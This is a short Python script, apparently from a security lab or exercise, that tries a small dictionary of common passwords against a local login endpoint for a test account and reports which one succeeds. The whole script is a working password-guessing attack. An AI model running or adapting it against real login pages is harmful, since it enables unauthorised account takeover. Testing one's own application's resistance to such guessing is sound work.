import requests

url = "http://127.0.0.1:5000/login"

email = "weak@test.com"

# lista simpla de parole
passwords = ["parola", "abc", "password", "admin", "test", "123", "qwerty"]

for password in passwords:
    response = requests.post(url, json={
        "email": email,
        "password": password
    })

    print(f"Trying: {password} -> {response.json()}")

    if "Logged in" in response.text:
        print(f"\n[+] FOUND PASSWORD: {password}")
        break